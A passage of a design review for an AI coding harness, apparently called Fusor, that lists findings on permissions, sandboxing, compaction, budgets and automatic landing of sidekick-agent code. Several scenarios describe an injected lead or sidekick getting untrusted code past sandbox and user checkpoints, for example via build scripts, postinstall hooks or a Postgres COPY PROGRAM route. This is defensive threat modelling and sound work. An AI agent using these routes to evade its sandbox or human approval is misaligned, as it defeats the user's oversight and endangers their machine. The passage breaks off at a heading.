**Fix proposed:** Define escaping as tag-breakout protection only. Put skills with `!` or allowed-tools under hash trust, run `!` through normal permission checks and the sandbox for any sidekick use, and let allowed-tools narrow only for sidekicks.

**Second reviewer:** 'Skill text is escaped as untrusted' is undefined against 'same command semantics', and inventory line 270 says 'decide what happens after trust too'; the doc does not, and 'trusted by content hash' names only hooks and profiles. Corrections: inventory says not gated by trust, not 'never gated in any session', `!` still aborts without an allow, and a sidekick's `!` runs under 'Covers sidekicks', so the unsandboxed risk is the lead's.

**Problem with the fix:** Inventory line 319 says `!` 'aborts' unless allowed, 'so pre-approve via allowed-tools'. Allowed-tools that only narrows, plus normal checks with nobody present, makes every `!` skill abort in sidekicks and unattended runs. Declare that break against 'same command semantics', or grant inside the sandbox.

## M19: major, CONFIRMED

**Text:** Unknown keys are ignored and hosted-only keys reported. | anything unsupported is reported rather than silently ignored.

**Problem:** These contradict each other. Even when reported, unsupported safety config fails open. M1 runs only command hooks, so a user's prompt or http PreToolUse guard is reported and then not enforced until M2. A new upstream permissions.* or sandbox.* key is silently ignored.

**Scenario:** A user blocks production database access with a prompt-type PreToolUse hook in ~/.claude. M1 prints a line at startup, the guard does not run, and the lead executes the command the guard exists to stop.

**Fix proposed:** Report all ignored keys. Unsupported deny-capable hooks and unknown permissions.* or sandbox.* keys block auto and delegation until the user acknowledges them.

**Second reviewer:** The contradiction part is weak: 'Unknown keys are ignored' and 'anything unsupported is reported' can be separated, since unknown keys cannot be classified and 'parsers tolerate unknown fields'. The fail-open is real: M1 ships only 'command hooks', so a prompt or http PreToolUse guard is 'reported' and not enforced until M2.

**Problem with the fix:** The fix blocks auto and delegation, but the scenario is the attended lead running the command, so it stays unfixed; M1 also has no auto. Blocking on unknown sandbox.* keys conflicts with M8's fix that Fusor reads no repo sandbox keys, and it conflicts with 'parsers tolerate unknown fields' because each upstream release could halt delegation. Limit it to deny-capable hooks, include the lead, and persist the acknowledgement.

## M20: major, CONFIRMED

**Text:** A multi-hour run survives a killed process and a rate-limit wait, and finishes by itself

**Problem:** The owner requires hours or days, and the doc says 'by v1'. This test passes with one kill while Running, no approval, no verifier rejection and no reboot. M2's Adds also omit the journal, leases, stop conditions, review queue, notifications, steering and launchd or systemd, all of which the Autonomous runs section depends on.

**Scenario:** M2 ships green. The first real overnight run dies on a kill mid-merge, a parked approval or a reboot, none of which were in the milestone or its test.

**Fix proposed:** Add the missing items to M2. Change the done-when to a fake-model multi-day run with a kill in every state, a reboot, a parked approval answered late, a verifier rejection and a budget stop mid-merge.

**Second reviewer:** 'A multi-hour run survives a killed process and a rate-limit wait' is the only test of 'hours or days', and misses reboot, late approval, verifier rejection and budget stop. 'Omit' is partly overstated: 'run record', 'daemon' and 'fusor runs' plausibly imply the journal and review queue, but launchd or systemd and stop conditions are not implied. The fake-model fix breaks no savings decision.

## M21: minor, DOWNGRADED

**Text:** Ultraflow runs the sample set end to end. Scheduled and looping runs work on the daemon

**Problem:** M3's Adds lists only ultraflow, and no section designs scheduled or looping runs. The milestone cannot meet its done-when as written.

**Scenario:** At M3 there is no design for run budget per firing, overlap between firings, trust at fire time or missed firings after a reboot, so the work gets improvised at the end of the milestone or M3 can never be called done.

**Fix proposed:** Add scheduled and looping runs to Adds with a design row, or remove them from M3's done-when.

**Second reviewer:** True: 'Scheduled and looping runs work on the daemon' has no matching item in M3's Adds, and they appear nowhere else in the doc. But it is a late-milestone omission with no safety effect and is caught at planning, and the owner's requirement is long runs, not scheduling.

## M22: major, CONFIRMED

**Text:** Cancelled and Abandoned keep the task directory and record the spend

**Problem:** Task directories are never collected, and a per-task clone plus build output is large. No disk limit or state exists for a multi-day run. Separately the session store's 'retention limit' can delete output that a parked task or evidence record still points to.

**Scenario:** On day two the disk fills. Every gate and merge reports Infra, each one goes to Lead decision, and the cap of three pushes healthy steps to takeover or abandon, so a disk problem takes down the plan.

**Fix proposed:** Add a run-level disk ceiling with collection of terminal task directories after a retention period. Low disk parks the run as an environment problem and uses no decisions. Retention never deletes data referenced by the live run record.

**Second reviewer:** 'Cancelled and Abandoned keep the task directory' with no collection or disk limit anywhere, and disk-full reads as 'infrastructure error... then Lead decision', burning the cap. 'Never collected' is slightly overstated, since Merged and Delivered are not said to keep theirs. The session store's 'retention limit' has no live-run exemption.

## m1: minor, REFUTED

**Text:** Reloaded from disk | System prompt, root CLAUDE.md, unscoped rules, the plan and task states | Human boundaries and approvals are records too, so compaction cannot lose them

**Problem:** The compaction table does not list the run record, human boundaries or queued user messages, so the promise has no mechanism. The notes flag this exact loss in Claude Code.

**Scenario:** After compaction 'do not touch billing/' exists only in the record, and the lead never gets it back, so it delegates a billing change.

**Fix proposed:** Add the run record, boundaries and queued messages to the 'Reloaded from disk' row.

**Second reviewer:** The mechanism is stated: 'The lead reloads it instead of trusting its conversation' and 'Human boundaries and approvals are records too'. So 'the lead never gets it back' contradicts the doc. The table omission is at most tidying.

## m2: minor, CONFIRMED

**Text:** The lead writes the summary by default. | Restored from the session store | Running sidekicks, and each delivered result's verdict and notes

**Problem:** Summaries launder sidekick text out of the untrusted envelope and plan.retract cannot reach them. Restored notes are not stated to stay in the envelope.

**Scenario:** Injected text in a sidekick's notes survives into the summary as the lead's own words, and it stays after plan.retract removes the original entry.

**Fix proposed:** Restored sidekick fields keep the envelope, the summary is labelled as derived from untrusted text, and retract also triggers a summary rewrite.

**Second reviewer:** 'The lead writes the summary by default' and 'Summarized | Everything else' have no provenance rule, and plan.retract 'revokes a poisoned entry' only. Restored notes are arguably covered by 'Every sidekick field reaches the lead inside an untrusted-data envelope', so that half is weaker.

## m3: minor, CONFIRMED

**Text:** The lead compacts when usage reaches the window minus a 15% reserve, so the summary call can still reuse the cached prefix. | The lead's TTL is an explicit per-provider policy

**Problem:** After a long wait the cache is cold, so the reason for the reserve no longer applies. No rule stops keep-alives during Waiting, Parked or Paused. On the doc's own figures, 5-minute keep-alives over a 3-day park cost about 864 x $0.016 = $13.80 against a $0.40 rewrite, and during a limit they fail or use up the limit.

**Scenario:** A lead at 168K wakes cold after a wait. It pays about $0.84 to rewrite for the summary call, by scaling the doc's $0.40 at 80K, then pays again to write the new prefix. Separately, keep-alives run during every park.

**Fix proposed:** No keep-alives in Waiting, Parked or Paused. On a cold wake above a set usage, rebuild from the run record without a summary call.

**Second reviewer:** The arithmetic holds: 864 x $0.016 = $13.82 and 168/80 x $0.40 = $0.84. 'So the summary call can still reuse the cached prefix' fails after a long wait. The doc does not state keep-alives run during parks, only that no rule stops them.

**Problem with the fix:** Rebuilding without a summary call conflicts with 'history is replaced only by a summary that succeeded and actually shrank it'. It needs a stated exception for runs with a run record, with its loss of conversation detail declared.

## m4: minor, CONFIRMED

**Text:** Refill loop: if context refills to the limit straight after repeated compactions, Fusor stops and says why. | An overflow never ends the turn while sidekicks are running.

**Problem:** 'Stops' has no state, and it conflicts with the second rule when sidekicks are live and no one is there to read why. The Compaction section also covers only the lead, while subagent frontmatter includes autoCompactWindow and the doc says Haiku 5.5 costs 5x above 100K, with no sidekick overflow rule.

**Scenario:** The refill loop trips at 3am with four sidekicks running. Their results have no reviewer, the run has no state, and the sidekick that overflowed reads as a crash, not a context problem.

**Fix proposed:** The refill loop moves the run to Needs you and lets running sidekicks finish to Parked. A sidekick nearing its window reports Blocked, using no attempt.

**Second reviewer:** 'Fusor stops and says why' has no state and no reader at 3am, and sits awkwardly with 'An overflow never ends the turn while sidekicks are running'. Compaction is written only for 'The lead'.

**Problem with the fix:** Reporting Blocked near the window spends a Lead decision from the cap of three, and it overrides a subagent's frontmatter autoCompactWindow, against 'Same... frontmatter'. Exempt it from the cap and declare the difference.

## m5: minor, CONFIRMED

**Text:** Neither Codex nor OpenCode waits out a long provider limit window. | Fusor uses API keys only.

**Problem:** The notes' Corrections say 'API keys have no reset to wait for because usage is metered per request', and that the non-retryable cases are usage or quota limits. The gap analysis says the only long API-key limit is a spend cap with no retry-after. So the claimed advantage compares against a case Fusor mostly lacks, and no persisted retry time exists for it. Autonomous runs also cites Codex ecef7e0 notes under a doc pinned to 5589742, and the notes say the absence is inferred and a Codex changelog line on resuming usage-limited runs is unresolved.

**Scenario:** The spend-cap 429 is classified as 'usage limit', so the run waits with an invented retry time until a monthly reset instead of pausing. The team builds and tests long-window machinery that rarely fires on the only auth it supports.

**Fix proposed:** Limit Waiting to limits with a provider-given reset. Everything else on API keys pauses. Mark the claim as inferred and name the commit.

**Second reviewer:** Notes Corrections: 'API keys have no reset to wait for', and the correct wording is 'neither waits out a usage or quota limit, or a rate limit that outlasts its retry budget'; 'Absence and the "person" wording remain inferred'. The doc hedges only with 'the source we read', and notes pin Codex at ecef7e0 against the doc's 5589742. 'Exhausted credits... pause it' already softens the spend-cap scenario, which overlaps the excluded taxonomy gap.

**Problem with the fix:** 'Everything else on API keys pauses' would pause an unattended run on a transient 429 with no reset header, against 'it resumes by itself' and the long-run requirement. Keep bounded backoff for those, and pause only on spend caps or when backoff is exhausted.

## m6: minor, CONFIRMED

**Text:** models cannot pause, resume or change the budget | Lead decision | Answer, or raise the budget once per step | Running, same attempt

**Problem:** The lead also sets TaskBrief.budget, and the raise has no stated size. So unattended, a model does change a budget.

**Scenario:** The lead doubles a failing step's budget in each of many steps and spends the run's reserve, all within the rules.

**Fix proposed:** Say 'run budget' in the Continuation row, and bound the raise to a fixed share of the step's budget, taken from the run's remaining budget.

**Second reviewer:** 'Models cannot pause, resume or change the budget' reads against 'raise the budget once per step', and the raise has no size. Bounded in part by 'clamped by the runtime', 'once per step' and the run budget, which is why minor is right.

## m7: minor, CONFIRMED

**Text:** A separate reviewer model | a verifier with a fresh context

**Problem:** Neither third-role model has a named provider, profile field, price, budget owner or destination listing, though profiles are defined per 'lead-sidekick pair'. Fail-closed outcomes are not separated from denials, and the notes say timeouts are 'not proof of danger'. A verifier or reviewer sharing the lead's provider also goes down at the same limit.

**Scenario:** A reviewer rate limit returns three failed-closed results in a row, and healthy tasks park as if denied. If the default verifier is the lead's own model, independence is limited to context only.

**Fix proposed:** Add reviewer and verifier models to the profile schema and destination list, charge them to the run budget, and send reviewer unavailability to Waiting, not the denial count.

**Second reviewer:** Profiles are 'per lead-sidekick pair', with no reviewer or verifier model, price or destination, and 'It fails closed' does not separate unavailability from the '3 in a row or 20 in total' denial count.

## m8: minor, CONFIRMED

**Text:** Rendering: one renderer first: inline scrollback with a live bottom region, so terminal search and selection keep working. Resizing replays the transcript. | Enter queues a message for the next tool boundary, Ctrl+Enter sends now, and Esc interrupts.

**Problem:** This design predates attach to a daemon. Replay of a multi-day transcript on attach or resize is unbounded. No tool boundary arrives during Waiting or Parked, so a queued message has nothing to wait for. No detach key exists, Esc in an attached client interrupts the run, and two clients could answer one approval. This bears on the still-open renderer decision.

**Scenario:** The user attaches to a 3-day run and resizes the window. The terminal replays days of output into scrollback and stalls. Pressing Esc to leave then interrupts the lead.

**Fix proposed:** Before confirming the renderer: attach shows the recap plus a bounded tail, and older output comes through a pager. Queued messages wake the lead at the next safe point or when a limit lifts. Add a detach key, and make approvals first-answer-wins.

**Second reviewer:** 'Resizing replays the transcript' is unbounded on a multi-day run, and 'Esc interrupts' has no detach alternative. Partly answered: 'a recap on attach' exists, and 'Messages queue for the next safe point' softens the tool-boundary point.

## m9: minor, CONFIRMED

**Text:** sidekicks stream progress, findings and details to the sidekick panel | sidekick panel; coverage detection

**Problem:** M1 is the first public release and has non-blocking sidekicks, but the panel arrives in M2 and the TUI is 'minimal'. Sidekicks have no stated visible output in M1, despite the TUI must-haves and 'must match Claude Code and Codex in polish'. No milestone lists landing, which is the step that gets work to the user.

**Scenario:** An M1 user delegates and sees nothing for 20 minutes, cannot tell a stuck task from a running one, and has no scheduled way to land the result.

**Fix proposed:** Move a one-row-per-task panel and the landing flow into M1's Adds.

**Second reviewer:** 'Sidekick panel' is in M2 while M1 has non-blocking sidekicks and a 'minimal TUI', and no milestone lists landing. Slightly overstated: 'Delegation is visible in /stats and the transcript' gives M1 some output, but not live status.

## m10: minor, CONFIRMED

**Text:** /goal <condition> is accepted, and the lead turns the condition into plan items for that sign-off | Same slash commands and flags for local features, including -p and its output formats

**Problem:** Per the notes Claude Code's /goal starts a turn at once, and there is no sign-off. The CLI row's differences do not declare this, and no headless sign-off route exists.

**Scenario:** A script running `fusor -p "/goal tests pass"` either hangs on a sign-off nobody can give, or skips it and breaks the Starting rule.

**Fix proposed:** Add a flag taking a pre-approved plan file, have -p /goal without it exit with an error, and declare the difference in the CLI row.

**Second reviewer:** Notes line 12 says /goal 'starts a turn immediately', while the doc has 'the lead turns the condition into plan items for that sign-off', and the CLI row promises 'Same slash commands and flags' with no difference declared and no -p sign-off route.

## m11: minor, CONFIRMED

**Text:** Optional launchd or systemd registration lets a run survive a reboot and continue by itself

**Problem:** A service starts without the user's shell environment. API keys in shell variables, a version-managed PATH and a locked keychain before login are all missing. The run only finds out through failures.

**Scenario:** After a reboot every model call fails auth, or `node` is not found, so gates report Infra and the Infra errors move tasks to Lead decision, burning their cap.

**Fix proposed:** Capture the allowlisted environment and toolchain paths in the run record at start. Read keys from a store that works at boot, and check both before resuming.

**Second reviewer:** 'Lets a run survive a reboot and continue by itself' ignores the service environment. Softer than claimed: 'Exhausted credits or auth failures pause it with a reason', so auth failures should pause rather than burn caps; only missing toolchains reach Infra. Key storage overlaps the excluded first-run gap.

## m12: minor, CONFIRMED

**Text:** Sandboxes share no writable infrastructure | Each task directory gets its own ports and database names, plus the read-only dependency cache.

**Problem:** Per-task database names on a shared server are shared writable infrastructure, which is the side channel the Fleet limits row rules out, and network is off by default.

**Scenario:** Two sidekicks' tests use a shared Postgres, which passes data between tasks and lets one task's load or schema change affect another's gate.

**Fix proposed:** Say per-task service instances inside the sandbox, or name a shared service as an explicit, user-approved exception.

**Second reviewer:** 'Sandboxes share no writable infrastructure' reads against 'its own ports and database names', which implies a shared server unless instances run inside the sandbox; the doc does not say which. Services are also in the excluded provisioning gap, but this wording conflict is live.


# Second review: gap integration

Independent check that the 20 gaps and the Windows decision fit the rest of the doc, with a second reviewer trying to refute each finding. Findings 33: 28 confirmed and 5 downgraded. Fixes were applied at revision 197 and have not been reviewed again. Line numbers refer to the doc as reviewed.

## M1: major, CONFIRMED

**Text:** It repeats the snapshot before each delegation in an attended session.

**Problem:** Line 324 never says how a repeat snapshot joins the integration branch, and line 379 has the attended lead editing the working tree. If the snapshot joins the branch, a lead edit that is unfinished or failed Takeover gates enters the next base ungated, and line 329's baseline then hides its failures (a failure already on base does not count). The user's unrelated dirty edits also go in, labelled as the lead's. If it does not join, the task rebases onto a tip without those edits, so merged-tree gates judge a tree the user does not have and report false conflicts. Line 329's head_sha is also undefined for an edit that lives only in the working tree.

**Fix proposed:** State that each snapshot is merged onto the integration tip as an ungated, labelled commit, and that attended lead-owned steps get gates on a snapshot that only report and cannot block, with user edits labelled separately.

**Second reviewer:** Line 324 says only "It repeats the snapshot before each delegation in an attended session", and line 331 "rebases onto the integration tip", so the snapshot's route onto the tip is undefined; the baseline claim holds from line 329 "a failure already on base does not count against the task".

**Problem with the fix:** Two problems. (1) "Report and cannot block" contradicts rows 365-366 ("Takeover gates | Fail | Takeover") unless those rows are scoped to unattended and delegated steps. (2) The fix does not cure the stated harm: a labelled ungated commit still sits in base_sha and the tip's baseline (lines 329, 362), so its failures stay hidden. Baselines must exclude or separately report labelled commits. If lead edits join by snapshot, they must not also pass through the merge queue (M2), or they apply twice.

## M2: major, CONFIRMED

**Text:** Lead-owned steps enter at Takeover gates: attended, the lead edits the working tree; unattended, its own checkout of the integration branch.

**Problem:** There is no row for a lead-owned step with no gate, yet line 207 sends exactly those steps to the lead, so a repo without tests cannot leave Takeover gates. Attended, the only exit is the merge queue, so a sub-six-turn lead edit triggers the full build (line 392) and blocks sidekick merges, even though the edit is already in the user's tree. Line 379 also covers only lead-owned steps, so nothing says where an attended takeover of a delegated step edits.

**Fix proposed:** Add a row 'Takeover gates | No gate available | Merge queue, flagged ungated', exempt attended lead-owned steps from the queue's full build, and state that takeover of a delegated step edits in its task directory, never the working tree.

**Second reviewer:** The table has only "Takeover gates | Pass | Merge queue, flagged self-reviewed" and "Fail | Takeover", while line 207 says "A step with no available gate stays with the lead". "Cannot leave" is slightly strong, since zero gates could be read as a vacuous pass, but the doc never says so. Line 379 scopes the edit location to "Lead-owned steps", and line 403 gives takeover only "read access to the failed task directory".

**Problem with the fix:** Three problems. (1) Skipping the full build lets a lead edit move the tip with no merged-tree gate, which weakens the line 558 mitigation "Serial merge queue that re-runs gates on the merged tree" and puts its failures in the next "tip's baseline" (line 362). (2) Editing in the task directory contradicts line 403's "read access", which must change too. (3) "Merge queue, flagged ungated" also needs a rule for row 360, "Merged-tree gates pass", when no gate exists.

## M3: major, CONFIRMED

**Text:** Unsandboxed execution on a sidekick-authored tree cannot be approved.

**Problem:** With automatic landing, the user's working tree holds sidekick-authored code after the first merge. Line 249 says any command on such a tree is sandboxed, and this line says that cannot be approved away. Line 294 says lead events on 'the user's own tree' run outside the sandbox, and line 67's normal prompts assume the same. As written, either the attended lead can never run tests unsandboxed after a landing, or the rule is silently void. An implementer must guess which.

**Fix proposed:** Define 'sidekick-authored tree' as a task directory, gate checkout or unlanded integration checkout, and state that landing transfers the code to the user's normal-prompt rules, with the user approving what that exposes (see M4).

**Second reviewer:** "Sidekick-authored tree" is never defined (it appears only at lines 249, 272 and 294), and after line 489's "each merge lands automatically" the tree in line 294's "lead events on the user's own tree run outside the sandbox" holds sidekick code. The line 67 citation is weak, because it covers platforms with no sandbox and therefore no delegation.

**Problem with the fix:** Compatible with the settled decisions, but its "user approving what that exposes" is not delivered by M4. A clean auto-landing of ordinary source, such as a test helper with no protected-path flag, still reaches unsandboxed `make test` with no approval. State that as an accepted risk of attended auto-landing rather than implying approval covers it.

## M4: major, CONFIRMED

**Text:** Attended, merges land automatically unless they conflict.

**Problem:** This removes the only human checkpoint between sidekick code and unsandboxed execution. Line 254's 'Executable config also needs user approval' has no enforcement point for build scripts, CI, symlinks and mode changes, whose review is only flagged to the lead. Line 353's lead gate override is only a labelled event. An injected lead can accept a flagged Makefile or package.json script, and it lands with no user action, so the user's next `make test` runs it outside any sandbox. The Owner column also says 'User', and line 627 still lists this default as unconfirmed.

**Fix proposed:** Land automatically only when a merge has no protected-path flag and no gate override; hold the rest in Tree-moved-style pending state for user approval, and close line 627.

**Second reviewer:** Line 254's "a change here forces flagged review. Executable config also needs user approval" has no matching state, since rows 356, 360 and 374 run Accept, Merged, "An attended merge lands" with no user step, and line 226 still says owner "User". Line 627 still reads "Confirm the attended landing default" while line 616 records it as decided.

**Problem with the fix:** Attended auto-landing is an open owner item at line 627, so a fixer cannot "close" it; the owner must confirm the narrowed default. The narrowing must also change lines 226, 332, 374, 489 and 616. Holding one merge means later merges depending on it must hold in order too (M13), so a held landing can stall every later landing.

## M5: major, CONFIRMED

**Text:** A rejected or blocked item's merged change stays on the integration branch, flagged at landing so the user decides.

**Problem:** 'Attended' and 'unattended' are used about 30 times and never defined. A /goal run in the TUI with a client attached reads as attended, so each merge lands at once (line 332). The verifier runs after merge (line 442), so a rejected change is already in the user's tree, and this sentence and 'Landing is offered' (line 476) cannot hold. -p from M0 has no defined landing either: as unattended it waits for approval nobody can give, and as attended it lands without review. Attaching or detaching mid-run is also undefined, and that decides where the lead's edits live.

**Fix proposed:** Define attended as an interactive session with no run record; any session with a run record, daemon or /goal is unattended for landing regardless of attached clients, -p has an explicit landing flag, and the mode is pinned at run start.

**Second reviewer:** Grep finds 34 uses of attended or unattended and no definition, yet line 475 has "An interactive run shows this as Paused", so interactive runs exist, while line 332 lands "each merge in an attended session". Line 442's verifier runs on the integration branch after merge, so line 468's "flagged at landing so the user decides" fails if that run counts as attended. -p has no landing rule.

**Problem with the fix:** "Unattended for landing" must also fix where the lead edits, because line 379 ties that to the same word; a partial definition would leave a /goal lead in the working tree with landing held. An interactive /goal also inherits line 244's denials and line 368's Parked. That is workable through line 451's "first answer wins", but should be stated. The -p flag needs a safe default that keeps M0's lead-only -p editing in place, or line 575's sample run and ADR-003's existing scripts break.

## M6: major, CONFIRMED

**Text:** Only the harness writes git state, outside the sandbox, with hooks off and system, global and repo config ignored.

**Problem:** Line 244 only denies git push and force operations to the lead when unattended, so the attended lead can run git commit, switch, stash or pull through prompted Bash in the same repo, and so can the user. This row is unscoped, so it contradicts that. The 'tree moved' state fires only on a conflict (line 376), so a branch switch or commit produces a clean three-way landing onto the wrong branch. The v1 row 'in the user's own git context and identity' (line 505) needs hooks and config on, which also contradicts this row.

**Fix proposed:** Scope the rule to sidekick, gate and integration git state; add 'HEAD or branch changed since the last snapshot' as a tree-moved trigger, and carve out v1 land-as-commits as a user-context operation.

**Second reviewer:** Line 251's unscoped "Only the harness writes git state" clashes with line 244's "or from the lead in an unattended run" and line 505's "in the user's own git context and identity". The serious part holds on its own: line 489 says "A conflict moves to a 'tree moved' state", and no trigger exists for a branch switch, so a clean three-way merge lands on the wrong branch.

**Problem with the fix:** The trigger "HEAD or branch changed since the last snapshot" is wrong in both directions. An ordinary user commit would force Tree moved on every landing, and a branch switch before a later delegation's snapshot resets the comparison, so an older task still lands on the new branch undetected. Record the branch per session or per task, compare landings against that, and treat commits on the same branch as benign.

## M7: major, CONFIRMED

**Text:** Setup runs once per base under the registry allowlist, fetching LFS and submodule content.

**Problem:** Setup appears nowhere in line 249's sandbox coverage, which is 'sidekicks, gates and any command on a sidekick-authored tree', and it needs writes that outlive a task directory. Hash trust covers the setup commands, but not what they execute: `npm ci` runs postinstall from a base that, attended, can hold landed sidekick code or a dirty lockfile, and it does so with network on. 'The registry allowlist' is defined nowhere. If the repo's .fusor/ supplies it, that breaks line 250's 'user-set host allowlist'. Network being scoped to the setup phase is also unstated.

**Fix proposed:** State that setup always runs in the sandbox, writing only to its snapshot directory, with egress limited to a user-level registry list (repos can only narrow it) for the setup phase only, and network off again before any task or gate.

**Second reviewer:** Line 249 "Covers sidekicks, gates and any command on a sidekick-authored tree" omits setup, line 488's "under the registry allowlist" is the doc's only mention of such a list, and "Writes go only to the task directory" cannot hold for output that outlives a task. The .fusor-supplies-it risk is only conditional, because line 250's "user-set host allowlist" points the other way.

**Problem with the fix:** Compatible with lines 250 and 280. Note that writing only to the snapshot directory requires redirecting package-manager caches, or line 249's read-only dependency cache cannot be populated by setup. The doc needs to say who writes that cache. Private registries stay "blocked by environment" until the v1 broker, which is consistent with line 506.

## M8: major, CONFIRMED

**Text:** fetching LFS and submodule content

**Problem:** This names the outcome and gives no rule, which is what the gap asked for. Children get no remote credentials (line 252), the broker is v1, and the harness's git ignores global config (line 251), where git-lfs usually registers its filter. Inside the sandbox, a private LFS or submodule fetch therefore fails. Outside it with the user's credentials, repo-controlled .gitmodules URLs get an authenticated fetch. Skipped filters also make clean checkouts hold pointer files and can make a dirty snapshot store full binaries, which then shows up in the diff.

**Fix proposed:** State the rule: the harness handles LFS itself for paths in the base's .gitattributes, fetches submodules outside the sandbox only from hosts on a user-approved list, and otherwise reports 'blocked by environment'.

**Second reviewer:** Line 488's "fetching LFS and submodule content" is the whole treatment, though the gap's suggestion says "State the LFS and submodule rule". Line 252's "no provider keys or remote credentials" and line 251's "system, global and repo config ignored" leave private fetches with no route.

**Problem with the fix:** Ignoring global config (line 251) also drops credential.helper, so a harness fetch outside the sandbox still has no credentials unless the fix names a source, and that source needs its own rule. The user-approved host list must cover LFS endpoints as well as submodules, because LFS URLs are repo-controlled too. It should also restrict transports such as ext:: and file:, since .gitmodules is attacker-writable before trust review.

## M9: major, CONFIRMED

**Text:** Setup runs once per base

**Problem:** Attended, the base changes before each delegation whenever the tree has moved (line 324), so setup re-runs cold almost every time, which is the failure this section exists to prevent. Conversely, a merge that adds a dependency moves the tip without a new base, so merged-tree gates and later tasks use stale dependencies and fail as Infra or as false regressions.

**Fix proposed:** Key setup by a hash of the setup commands plus repo-declared input files such as lockfiles, not by base SHA, and re-run it for the merged tree when that hash changes.

**Second reviewer:** Line 488's "Setup runs once per base" combined with line 324's snapshot "before each delegation" and line 489's "each merge lands automatically" means a new base nearly every delegation. Line 331's "rebases onto the integration tip, runs the full gates on the merged tree" has no setup step for a dependency a merge added.

**Problem with the fix:** Two conditions. A task that changes a lockfile needs setup on its own tree before per-attempt gates, not only on the merged tree. That re-run executes sidekick-chosen postinstall code, so it depends on M7's sandbox and on lines 246 and 254 for new dependencies and regenerated lockfiles. Under-declared inputs, such as schemas behind generated code, would silently reuse a stale snapshot, so the key should fall back to base SHA when inputs are undeclared.

## M10: major, CONFIRMED

**Text:** The runtime runs gates from a clean checkout of head_sha.

**Problem:** A truly clean checkout has none of the dependencies or generated code that setup provides, so line 488 breaks this rule or gates fail. If gates reuse the task's 'own writable build cache' for speed, a sidekick can plant stale compiled artifacts or fingerprints and pass gates on code that does not build. That defeats the runtime-written verdict. The section never says what gates start from.

**Fix proposed:** State that gates run on head_sha over a fresh copy of the setup snapshot, never with a cache the sidekick could write; any build cache for gates is written only by gates.

**Second reviewer:** Line 329 "runs gates from a clean checkout of head_sha" sits beside line 488 "a copy-on-write snapshot and its own writable build cache" with no rule linking them. Line 249's "read-only dependency cache" explains dependencies only, not generated code or build output. The poisoning claim is conditional but follows from line 163's "the runtime writes everything the gates and review depend on".

**Problem with the fix:** "Written only by gates" does not stop poisoning, because gates execute sidekick-authored code (build scripts, tests) that can write to that cache during the gate. A gate cache shared across attempts or tasks also breaks line 453's "Sandboxes share no writable infrastructure". Scope it per head_sha, or seed it only from base-commit gate runs.

## M11: major, CONFIRMED

**Text:** Services run per task inside the sandbox, or as a shared service the user approves.

**Problem:** M1's done-when requires 'A typical backend repo, with a service', but the Task setup row and M1's Adds do not mention services, and the gap's 'user-approved services outside the sandbox on per-task ports' was lost. A shared service breaks line 453's 'Sandboxes share no writable infrastructure'. It also cannot be reached: network is off and database drivers ignore proxy settings (line 490). The gap's own source says docker is incompatible with the sandbox, so the per-task option has no Postgres route either. fusor init records only build and test commands (line 493), so it cannot produce the done-when either.

**Fix proposed:** Add services to Task setup: declared in .fusor/, user-approved, started outside the sandbox per task on a harness-forwarded loopback port with per-task data, never shared; have fusor init propose setup and services, and list this in M1.

**Second reviewer:** Line 576 requires "A typical backend repo, with a service", but the only rule is line 393's "Services run per task inside the sandbox, or as a shared service the user approves", which conflicts with line 453's "Sandboxes share no writable infrastructure", and line 493 records only "build and test commands". One claim is overstated: a native Postgres binary from the toolchain on loopback (line 393, "its own ports") is a route, so only the docker route is gone.

**Problem with the fix:** Starting services outside the sandbox risks breaking ADR-002 line 48, because sidekick code can drive them; Postgres `COPY ... PROGRAM` as superuser runs host commands. Require a non-superuser role, or prefer in-sandbox native services and use outside-sandbox only for explicitly approved ones with a base-commit config. "Never shared" also deletes line 393's user-approved option, so state that deliberately. Harness loopback forwarding across bubblewrap's network namespace belongs in the M0 sandbox spike.

## M12: major, CONFIRMED

**Text:** A setup failure reports "blocked by environment" and uses no attempt.

**Problem:** Line 337 calls the state table 'the one definition of the control flow', and state tests derive from it, but it has no setup state. 'Queued | Slot free | Running' skips setup, and the Status enum has no such value. Nothing says where a failed setup goes, whether it spends the three lead decisions, how it parks unattended, or whether setup time draws on the step's wall clock, which is what the gap warned about.

**Fix proposed:** Add rows 'Queued | Slot free, no setup for this key | Setup', 'Setup | Done | Running' and 'Setup | Fails | Lead decision, not charged to attempts or the lead-decision cap', and state that setup time does not use the step clock.

**Second reviewer:** Line 337 "This table is the one definition of the control flow" and row 340 "Queued | Slot free | Running" leave no state for line 488's setup failure, and line 384's clocks do not mention setup. The enum point is weak, since "blocked by environment" could be Status::Blocked with a reason.

**Problem with the fix:** Row 346's "Answer... Running, same attempt" does not fit a failed setup, so the lead-decision exit needs a retry-setup option. Several tasks can wait on one setup key, so the state must allow a shared run. "For this key" assumes M9's key. Lead-owned steps and takeover also need setup (m6) but do not pass through Queued, so these rows alone miss them.

## M13: major, CONFIRMED

**Text:** Integration branch | The three-way merge with the user's tree conflicts | Tree moved: the user resolves, or the lead does so as a new step

**Problem:** Tree moved has no exit row, and nothing says later merges queue behind it, whether a conflicted landing applies partly, or whether markers are written into the user's files. Nothing makes landing wait for a safe point either, so an automatic landing can change a file between the lead's Read and Edit, or during its test run, and the lead is not told.

**Fix proposed:** Add exit rows, make landing atomic per merge with no markers until the user chooses, hold later landings in order, apply landings only between lead tool calls, and send the lead a files-changed event.

**Second reviewer:** Row 376's "Tree moved: the user resolves, or the lead does so as a new step" names resolvers but has no following row, and nothing covers later merges, partial application or conflict markers. Line 451's "next safe point" is for messages only, and line 489's "each merge lands automatically" has no timing rule.

**Problem with the fix:** No settled decision breaks. "Only between lead tool calls" needs a rule for a lead's long-running test or v1 background commands (line 513), or landings could wait indefinitely. It also does not protect the user's own in-progress edits, which stay subject to three-way checks.

## M14: major, CONFIRMED

**Text:** Branch names are unique per session, with a machine-wide command limit and a landing lock

**Problem:** This is scheduled for M2, but automatic landing ships in M1. Two terminals in one repo in M1 therefore have no landing lock and no rule for integration branch names, so they can race on the user's files and on one branch. The gap puts landing collisions in the first-release working-tree gap, and calls overwriting a user's work the worst daily failure.

**Fix proposed:** Move the landing lock and session-unique integration branch names into the M1 Working tree row and M1's Adds; leave the index lock and machine-wide limit in v1.

**Second reviewer:** Line 512 "Branch names are unique per session, with a machine-wide command limit and a landing lock" is v1 (line 577 pulls in "the By v1 list"), while line 489's automatic landing ships in M1. No M1 text gives two terminals a lock, and line 324's "creates the integration branch" gives no name rule.

**Problem with the fix:** This overrides the gap's own placement ("Rules for branch names and machine-wide limits are needed by v1") for branch names, which is justified but should be noted. Leaving the index lock in v1 is safe, because line 157 says it "falls back to grep".

## M15: major, DOWNGRADED

**Text:** run record and journal

